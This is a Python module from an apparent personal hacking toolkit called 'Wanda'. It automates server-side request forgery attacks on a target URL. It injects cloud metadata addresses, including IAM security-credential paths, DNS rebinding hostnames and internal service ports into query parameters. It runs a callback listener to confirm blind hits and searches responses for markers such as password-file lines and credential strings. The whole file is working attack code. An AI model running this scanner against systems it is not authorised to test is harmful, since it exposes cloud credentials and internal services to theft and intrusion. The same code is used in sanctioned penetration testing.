# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/web_ssrf_local.py — REPLACE. DNS rebinding + local listener + OOB detection.
import socket
import threading
import time
import urllib.parse
import re
import os
import json
from core.colors import C, module, info, found, warn, err, success, divider
from core.http import get_client

MODULE_INFO = {
    "name": "web_ssrf_local",
    "category": "web",
    "description": "SSRF — local listener, DNS rebinding, cloud metadata, internal ports",
    "short_desc": "SSRF + DNS rebinding",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "TARGET": None,
    "CALLBACK_PORT": "9999",
    "LAN_IP": "",
    "REBIND_DOMAIN": "",     # optional: your DNS rebinding domain (e.g. 7f000001.1u.ms)
    "REBIND_IP": "127.0.0.1",# what the rebind domain should resolve to
    "PROBES": "url,cloud,metadata,rebind",
    "DELAY": "0.3",
}
REQUIRED = ["TARGET"]

_hits = []
_hits_lock = threading.Lock()

REBIND_HOSTS = [
    "spoofed.burpcollaborator.net",
    "127.0.0.1.nip.io",
    "localtest.me",
    "127.0.0.1.sslip.io",
    "0x7f000001.1u.ms",
    "make-127-0-0-1-rebind-169-254-169-254-rr.1u.ms",
]

CLOUD_METADATA = [
    "http://169.254.169.254/latest/meta-data/",
    "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
    "http://169.254.169.254/metadata/v1/",
    "http://metadata.google.internal/computeMetadata/v1/",
    "http://100.100.100.200/latest/meta-data/",
    "http://192.0.0.192/latest/meta-data/",
]

INTERNAL_PORTS = [
    "http://127.0.0.1:22/", "http://127.0.0.1:3306/",
    "http://127.0.0.1:5432/", "http://127.0.0.1:6379/",
    "http://127.0.0.1:8080/", "http://127.0.0.1:9200/",
    "http://127.0.0.1:27017/",
]

INTERNAL_MARKERS = ["ami-id", "instance-id", "security-credentials",
                    "redis_version", "root:x:0:0", "computeMetadata",
                    "ssh-rsa", "uid="]


def _detect_lan_ip():
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80))
        ip = s.getsockname()[0]
        s.close()
        return ip
    except Exception:
        return None


def _start_listener(port):
    srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    srv.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    srv.settimeout(0.5)
    try:
        srv.bind(("0.0.0.0", port))
        srv.listen(5)
    except Exception as e:
        return None, str(e)

    def _serve():
        while True:
            try:
                conn, addr = srv.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            except Exception:
                continue
            try:
                conn.settimeout(1)
                data = conn.recv(2048)
                with _hits_lock:
                    _hits.append((addr, data.decode("utf-8", "ignore")))
                conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\nok")
            except Exception:
                pass
            finally:
                try:
                    conn.close()
                except Exception:
                    pass

    t = threading.Thread(target=_serve, daemon=True)
    t.start()
    return srv, None


def _send_param(client, url, param, value):
    parsed = urllib.parse.urlparse(url)
    qs = {k: (v[0] if v else "") for k, v in urllib.parse.parse_qs(parsed.query, keep_blank_values=True).items()}
    if param and param not in qs:
        qs[param] = value
        base = urllib.parse.urlunparse(parsed._replace(query=""))
        return client.get(base + "?" + urllib.parse.urlencode(qs), timeout=10)
    qs[param] = value
    base = urllib.parse.urlunparse(parsed._replace(query=""))
    return client.get(base + "?" + urllib.parse.urlencode(qs), timeout=10)


def _has_marker(body):
    low = (body or "").lower()
    for m in INTERNAL_MARKERS:
        if m.lower() in low:
            return m
    return None


def run(options, findings=None):
    target = options["TARGET"].strip()
    port = int(options.get("CALLBACK_PORT", "9999"))
    rebind_domain = options.get("REBIND_DOMAIN", "").strip()
    probes_str = options.get("PROBES", "").lower()
    delay = float(options.get("DELAY", "0.3"))

    client = get_client(findings.workspace if findings else "default")
    module("SSRF (LOCAL + REBINDING)")
    info(f"Target: {target}")

    lan_ip = options.get("LAN_IP", "").strip() or _detect_lan_ip()
    if not lan_ip:
        err("cannot detect LAN IP — set LAN_IP=xx.xx.xx.xx")
        return
    info(f"LAN IP: {lan_ip}")

    srv, err_msg = _start_listener(port)
    if err_msg:
        err(f"listener bind failed: {err_msg}")
        return
    info(f"listener: http://{lan_ip}:{port}/")

    # get params
    parsed = urllib.parse.urlparse(target)
    params = list(urllib.parse.parse_qs(parsed.query).keys())
    if not params:
        info("no query params — trying common names")
        params = ["url", "next", "redirect", "uri", "image", "file", "path", "dest", "fetch", "callback"]

    probes = []
    if "url" in probes_str or "callback" in probes_str:
        probes.append(("local", f"http://{lan_ip}:{port}/ssrf-{int(time.time())}"))
        probes.append(("local", f"http://{lan_ip}:{port}/"))
    if "cloud" in probes_str or "metadata" in probes_str:
        for m in CLOUD_METADATA[:4]:
            probes.append(("cloud", m))
    if "rebind" in probes_str or "dns" in probes_str:
        for h in REBIND_HOSTS[:4]:
            probes.append(("rebind", f"http://{h}/"))
        if rebind_domain:
            probes.append(("rebind", f"http://{rebind_domain}/"))
    if not probes:
        probes.append(("local", f"http://{lan_ip}:{port}/"))

    divider()
    info(f"testing {len(params)} param(s) x {len(probes)} probe(s)")
    hits = 0

    for param in params:
        for kind, probe in probes:
            info(f"  {param} = {probe}")
            r = _send_param(client, target, param, probe)
            if r and r.ok:
                m = _has_marker(r.body)
                if m:
                    found(f"SSRF via {kind}: param={param} marker={m}")
                    hits += 1
                    if findings:
                        findings.add_vuln({
                            "type": f"ssrf_{kind}",
                            "url": target,
                            "param": param,
                            "detail": f"payload {probe!r} → marker {m}",
                        }, severity="HIGH")
                    break
                if kind == "rebind":
                    # check if response has localhost-like content
                    if any(w in (r.body or "").lower() for w in ("localhost", "127.0.0.1", "internal")):
                        found(f"SSRF via rebind: param={param} response contains local markers")
                        hits += 1
                        if findings:
                            findings.add_vuln({
                                "type": "ssrf_rebind",
                                "url": target,
                                "param": param,
                                "detail": f"rebind host {probe} — got internal-looking response",
                            }, severity="HIGH")
                        break
            time.sleep(delay)

    time.sleep(1)
    srv.close()

    divider()
    with _hits_lock:
        if _hits:
            found(f"BLIND SSRF CONFIRMED — {len(_hits)} callback(s)")
            for addr, data in _hits[:5]:
                print(f"  {C.CYAN}{addr[0]}:{addr[1]}{C.RESET}  {data[:120]!r}")
            if findings:
                findings.add_vuln({
                    "type": "ssrf_blind_confirmed",
                    "url": target,
                    "detail": f"callback from {_hits[0][0][0]}",
                }, severity="HIGH")
            hits += 1

    if hits:
        success(f"SSRF — {hits} confirmed")
    else:
        info("SSRF — no detection")
        info("note: for internet targets use COLLAB_HOST (interact.sh, Burp collab)")
